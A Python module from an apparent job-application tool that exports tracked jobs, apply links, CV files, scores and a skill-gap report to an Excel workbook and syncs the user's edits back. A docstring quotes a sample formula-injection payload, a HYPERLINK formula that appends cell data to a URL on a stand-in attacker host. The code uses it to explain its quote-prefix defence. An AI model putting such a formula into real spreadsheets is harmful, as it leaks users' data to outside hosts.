"""output/applications.xlsx: Apply links, files, scores; your Status/Notes edits sync back."""
from __future__ import annotations

from dataclasses import dataclass
from datetime import date
from pathlib import Path
from typing import Any

from ..documents.ats import ats_score
from ..documents.folder import application_files
from ..domain.rules import safe_url
from ..infra import db
from ..infra.config import Settings
from ..infra.paths import app_dir
from .tracker import EDITABLE, HEADERS, SHEET, STATUS_CHOICES, VISA_LABELS, XLSX_NAME, tracked_rows

_FORMULA_START = ("=", "+", "-", "@", "\t", "\r")


def text_cell(ws, row: int, column: int, value):
    """Write a value from job feeds, agents or the user as data, never as a formula. openpyxl turns
    any string starting with "=" into a live formula (and the workbook recalculates on open), so a
    posting titled '=HYPERLINK("https://evil.example/?"&A1,"Apply")' would run in Excel: formula
    injection. Such strings are stored as text with Excel's quote prefix, so they stay text when edited."""
    cell = ws.cell(row, column, value)
    if isinstance(value, str) and value.startswith(_FORMULA_START):
        cell.data_type = "s"
        cell.quotePrefix = True
    return cell


def sync_from_excel(settings: Settings) -> int:
    """Reads your Status/Notes edits from applications.xlsx back into the tracker."""
    path = settings.output_dir / XLSX_NAME
    if not path.exists():
        return 0
    from openpyxl import load_workbook
    try:
        ws = load_workbook(path, data_only=True)[SHEET]
    except (KeyError, OSError, ValueError):
        return 0
    header_row = _header_row(ws)
    if header_row is None:
        return 0
    col = {ws.cell(header_row, c).value: c for c in range(1, ws.max_column + 1)}
    conn = db.connect(settings.db_path)
    changed = 0
    for r in range(header_row + 1, ws.max_row + 1):
        job_id = ws.cell(r, col["Job ID"]).value
        row = db.get(conn, str(job_id)) if job_id else None
        if not row:
            continue
        status = str(ws.cell(r, col["Status"]).value or "").strip().lower()
        notes = ws.cell(r, col["Notes"]).value
        notes = str(notes).strip() if notes is not None else None
        if status in db.STATUSES and status != row["status"]:
            extra = {"applied_at": date.today().isoformat()} if status == "applied" and not row["applied_at"] else {}
            db.set_status(conn, row["id"], status, **extra)
            changed += 1
        if notes != (row["notes"] or None) and notes is not None:
            conn.execute("UPDATE jobs SET notes = ? WHERE id = ?", (notes, row["id"]))
            conn.commit()
            changed += 1
    return changed


def _header_row(ws) -> int | None:
    for r in range(1, min(ws.max_row, 10) + 1):
        if ws.cell(r, 1).value == HEADERS[0] and "Role" in [ws.cell(r, c).value for c in range(1, 8)]:
            return r
    return None


def write_excel(settings: Settings) -> Path:
    from openpyxl import Workbook

    st = _Styles.create()
    wb = Workbook()
    last = _applications_sheet(wb.active, settings, tracked_rows(settings), st)
    _summary_sheet(wb.create_sheet("Summary"), last, st)
    wb.calculation.fullCalcOnLoad = True   # Excel computes the COUNTIFs when it opens the file
    _gaps_sheet(wb.create_sheet("Skill gaps"), settings, st)
    path = settings.output_dir / XLSX_NAME
    path.parent.mkdir(parents=True, exist_ok=True)
    wb.save(path)
    return path


@dataclass(frozen=True)
class _Styles:
    """Fonts and fills shared by every sheet (openpyxl is imported only when a workbook is written)."""
    title: Any
    note: Any
    head: Any
    head_fill: Any
    body: Any
    bold: Any
    link: Any
    edit_fill: Any

    @classmethod
    def create(cls) -> _Styles:
        from openpyxl.styles import Font, PatternFill
        f = "Arial"
        return cls(title=Font(name=f, size=14, bold=True), note=Font(name=f, size=9, italic=True, color="555555"),
                   head=Font(name=f, bold=True, color="FFFFFF"), head_fill=PatternFill("solid", fgColor="1F3A5F"),
                   body=Font(name=f, size=10), bold=Font(name=f, bold=True),
                   link=Font(name=f, color="0563C1", underline="single"),
                   edit_fill=PatternFill("solid", fgColor="FFF2CC"))


def _title(ws, title: str, note: str, st: _Styles) -> None:
    ws["A1"] = title
    ws["A1"].font = st.title
    if note:
        ws["A2"] = note
        ws["A2"].font = st.note


def _column_headers(ws, row: int, names: list[str], st: _Styles) -> list:
    cells = [ws.cell(row, c, name) for c, name in enumerate(names, 1)]
    for cell in cells:
        cell.font, cell.fill = st.head, st.head_fill
    return cells


def _link(cell, url: str | None, text: str, st: _Styles) -> None:
    cell.value = text
    if url:
        cell.hyperlink = url
    cell.font = st.link if url else st.body


_WIDTHS = {"Status": 13, "Fit": 6, "Visa": 9, "ATS": 7, "Eval": 6, "Verdict": 11, "Role": 42, "Company": 22,
           "Location": 24, "Apply": 10, "CV (PDF)": 10, "CV (Word)": 10, "Cover letter (PDF)": 16,
           "Applied on": 12, "Link checked": 16, "Notes": 40, "Job ID": 14}
_HEADER_ROW = 4                                    # column headers; data starts on the next row
_FILE_COLUMNS = (("CV (PDF)", "cv_pdf"), ("CV (Word)", "cv_docx"), ("Cover letter (PDF)", "letter_pdf"))


def _applications_sheet(ws, settings: Settings, rows: list, st: _Styles) -> int:
    """One row per tracked job; only Status and Notes are meant to be edited. Returns the last data row."""
    from openpyxl.styles import Alignment, Border, Side
    from openpyxl.utils import get_column_letter
    from openpyxl.worksheet.datavalidation import DataValidation

    ws.title = SHEET
    _title(ws, "Job applications",
           "Rows marked 'triaged' scored 60-69 at an employer that sponsors: worth a look. "
           "Edit only the yellow columns: Status (pick from the list) and Notes. Click Apply to open "
           "the application page; every link was checked when this file was written. "
           "Your edits are read back on the next `jobhunt report`.", st)
    ws.merge_cells(start_row=2, start_column=1, end_row=2, end_column=len(HEADERS))
    ws["A2"].alignment = Alignment(wrap_text=True, vertical="top")
    ws.row_dimensions[2].height = 28

    hdr = _HEADER_ROW
    for cell in _column_headers(ws, hdr, HEADERS, st):
        cell.alignment = Alignment(vertical="center", wrap_text=True)
    col = {name: c for c, name in enumerate(HEADERS, 1)}
    rule = Border(bottom=Side(style="thin", color="D0D0D0"))
    for i, r in enumerate(rows, start=hdr + 1):
        folder = app_dir(settings.output_dir, r)
        values = {
            "Status": r["status"], "Fit": r["fit_score"],
            "Visa": r["visa_status"] if r["visa_status"] in VISA_LABELS else "",
            "Role": r["title"], "Company": r["company"], "Location": r["location"],
            "Applied on": r["applied_at"] or "", "Link checked": (r["link_checked_at"] or "")[:16],
            "Notes": r["notes"] or "", "Job ID": r["id"],
        }
        for name, c in col.items():
            cell = text_cell(ws, i, c, values.get(name, ""))
            cell.font, cell.border = st.body, rule
            cell.alignment = Alignment(vertical="top", wrap_text=name in ("Role", "Notes", "Location"))
            if name in EDITABLE:
                cell.fill = st.edit_fill
        apply_url = safe_url(r["apply_url"]) if r["link_status"] == "open" else None
        _link(ws.cell(i, col["Apply"]), apply_url, "Apply" if apply_url else "link not verified", st)
        score = ats_score(folder)
        ws.cell(i, col["ATS"], f"{score}%" if score is not None else "")
        ws.cell(i, col["Eval"], r["eval_score"] if r["eval_score"] is not None else "")
        text_cell(ws, i, col["Verdict"], (r["eval_verdict"] or "").replace("_", " "))
        files = application_files(folder)
        for name, key in _FILE_COLUMNS:
            f = files.get(key)
            _link(ws.cell(i, col[name]), f.resolve().as_uri() if f else None, f.suffix[1:].upper() if f else "", st)

    last = max(hdr + 1, hdr + len(rows))
    dv = DataValidation(type="list", formula1='"' + ",".join(STATUS_CHOICES) + '"', allow_blank=False)
    ws.add_data_validation(dv)
    dv.add(f"A{hdr + 1}:A{last + 200}")
    for name, c in col.items():
        ws.column_dimensions[get_column_letter(c)].width = _WIDTHS[name]
    ws.freeze_panes = ws.cell(hdr + 1, 1)
    ws.auto_filter.ref = f"A{hdr}:{get_column_letter(len(HEADERS))}{last}"
    return last


def _summary_sheet(sm, last: int, st: _Styles) -> None:
    """Live counts from the Status column, so they update as you edit. The only real formulas in the
    workbook are these, and none of them contains job, agent or user text."""
    _title(sm, "Pipeline summary", "", st)
    _column_headers(sm, 3, ["Status", "Count"], st)
    status_range = f"'{SHEET}'!$A${_HEADER_ROW + 1}:$A${last + 200}"
    for k, status in enumerate(STATUS_CHOICES, start=4):
        sm.cell(k, 1, status).font = st.body
        sm.cell(k, 2, f'=COUNTIF({status_range},"{status}")').font = st.body
    total_row = 4 + len(STATUS_CHOICES)
    sm.cell(total_row, 1, "Total").font = st.bold
    sm.cell(total_row, 2, f"=SUM(B4:B{total_row - 1})").font = st.bold
    sm.cell(total_row + 2, 1, f"Written {date.today().isoformat()} by jobhunt export.").font = st.note
    sm.column_dimensions["A"].width = 16
    sm.column_dimensions["B"].width = 10


def _gaps_sheet(gs, settings: Settings, st: _Styles) -> None:
    from openpyxl.styles import Alignment

    from ..services import gaps
    rep = gaps.analyse(settings)
    _title(gs, "Skills and certifications you're missing most often",
           f"Across {rep.roles} roles where you scored fit >= {rep.min_fit}. "
           "Each gap counts once per role. Source: the fit scorer's gap notes and the postings' text.", st)

    def gap_rows(start: int, items: list, with_share: bool = True) -> int:
        """name | roles | share rows from `start`; returns the row after a blank spacer."""
        for i, g in enumerate(items, start=start):
            text_cell(gs, i, 1, g.name).font = st.body
            gs.cell(i, 2, g.jobs).font = st.body
            if with_share:
                share = gs.cell(i, 3, g.share)
                share.font, share.number_format = st.body, "0%"
        return start + len(items) + 1

    _column_headers(gs, 4, ["Skill gap", "Roles", "Share", "How to close it"], st)
    next_row = gap_rows(5, rep.skills)
    for i, g in enumerate(rep.skills, start=5):
        how = text_cell(gs, i, 4, g.how)
        how.font, how.alignment = st.body, Alignment(wrap_text=True, vertical="top")
    _column_headers(gs, next_row, ["Certification asked for (not on your CV)", "Roles", "Share"], st)
    next_row = gap_rows(next_row + 1, rep.certs)
    gs.cell(next_row, 1, "Logistics (not skills)").font = st.bold
    gap_rows(next_row + 1, rep.logistics, with_share=False)
    for column, width in zip("ABCD", (58, 8, 8, 80), strict=True):
        gs.column_dimensions[column].width = width
